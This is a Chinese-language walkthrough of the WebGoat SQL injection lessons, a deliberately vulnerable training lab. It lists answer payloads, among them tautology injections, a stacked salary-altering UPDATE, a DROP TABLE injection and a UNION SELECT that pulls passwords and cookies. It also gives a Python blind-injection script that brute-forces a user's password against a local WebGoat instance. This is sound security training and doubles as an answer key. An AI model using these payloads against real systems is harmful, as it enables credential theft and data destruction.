# 第四章：渗透测试靶场实战
## WebGoat - A3 Injection - SQL Injection(intro) 部分

### SQL Injection (intro) - 2
```sql
SELECT department FROM employees WHERE auth_tan='LO9S2V';
```
![](intro2.png)
### SQL Injection (intro) - 3
```sql
UPDATE employees SET department = 'Sales' WHERE auth_tan='TA9LL1'
```
![](intro3.png)
### SQL Injection (intro) - 4
```sql
ALTER TABLE employees ADD phone varchar(20)
```
![](intro4.png)
### SQL Injection (intro) - 5
```sql
GRANT all ON grant_rights TO unauthorized_user
```
![](intro5.png)
### SQL Injection (intro) - 9
```sql
SELECT * FROM user_data WHERE first_name = 'John' and last_name = '' or '1' = '1'
```
![](intro9.png)
### SQL Injection (intro) - 10
```sql
SELECT * From user_data WHERE Login_Count = 1 and userid= 1 or 1=1
```
![](intro10.png)
### SQL Injection (intro) - 11
```sql
3SL99A' or 1=1 --
```
![](intro11.png)
### SQL Injection (intro) - 12
```sql
3SL99A' or 1=1; UPDATE employees SET SALARY = '99999999' WHERE auth_tan='3SL99A'--
```
![](intro12.png)
### SQL Injection (intro) - 13
```sql
or '; drop table access_log --
```
![](intro13.png)
## WebGoat - A3 Injection - SQL Injection(advanced) 1-3 部分

### SQL Injection (advanced) - 3
```sql
Dave' UNION SELECT userid, user_name, password, cookie, null, null, null FROM user_system_data; --
```
![](advanced3.png)

### SQL Injection (advanced) - 4

#### 使用burpsuite对目标网页进行抓包
![](抓包.png)

#### 尝试注册用户tom，发现已经存在名为tom的用户
![](尝试以tom注册.png)

#### 构造真假结果判断密码长度
![](得知密码长度.png)

#### 通过编写代码获取密码
![](编写python代码.png)
```py
import requests
#生成一个a-z的字母列表
str_list = [chr(i) for i in range(97,123)]

url = "http://127.0.0.1:8080/WebGoat/SqlInjectionAdvanced/challenge"

password = ""
#分别对24位按照a~z进行猜测
for i in range(1,24):
    for s in str_list:
        #使用i和s两个变量分别进行遍历
        putdata =f"username_reg=tom' and substring(password,{i},1)='{s}'-- &email_reg=tom%40tom.com&password_reg=123&confirm_password_reg=123"
        headers = {"User-Agent":"yak","Content-Type":"application/x-www-form-urlencoded; charset=UTF-8","Cookie":"JSESSIONID=ads74HzYe6Ax0PXxQ70oC6_Si1loaJQw3vKA_STb"}
        res = requests.put(url,putdata,headers=headers)
        resp = res.text.find("already exists please")
        if resp != -1:
            password += s
    print(password)
```
获取密码为thisisasecretfortomonly

#### 以tom的身份登录
![](finish.png)
